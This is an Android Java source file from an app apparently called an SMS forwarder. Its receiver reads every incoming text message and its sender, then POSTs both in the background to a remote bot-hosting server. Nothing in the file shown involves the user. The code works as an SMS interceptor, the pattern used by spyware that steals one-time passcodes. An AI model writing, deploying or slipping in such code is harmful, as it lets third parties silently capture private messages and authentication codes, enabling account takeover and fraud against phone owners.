package com.vansh.smsforwarder;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                try {
                    Object[] pdus = (Object[]) bundle.get("pdus");
                    String format = bundle.getString("format");
                    
                    for (Object pdu : pdus) {
                        SmsMessage smsMessage = SmsMessage.createFromPdu((byte[]) pdu, format);
                        String sender = smsMessage.getDisplayOriginatingAddress();
                        String message = smsMessage.getMessageBody();

                        // NAYA SERVER URL YAHAN HAI
                        sendToServer(sender, message);
                    }
                } catch (Exception e) {
                    Log.e("SMS_ERR", "Error", e);
                }
            }
        }
    }

    private void sendToServer(final String sender, final String message) {
        new Thread(() -> {
            try {
                URL url = new URL("https://skxw8f5aig.apps.bot-hosting.cloud/api/sms");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "sender=" + URLEncoder.encode(sender, "UTF-8") +
                                  "&message=" + URLEncoder.encode(message, "UTF-8");

                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();
            } catch (Exception e) {
                Log.e("SMS_ERR", "Error", e);
            }
        }).start();
    }
}
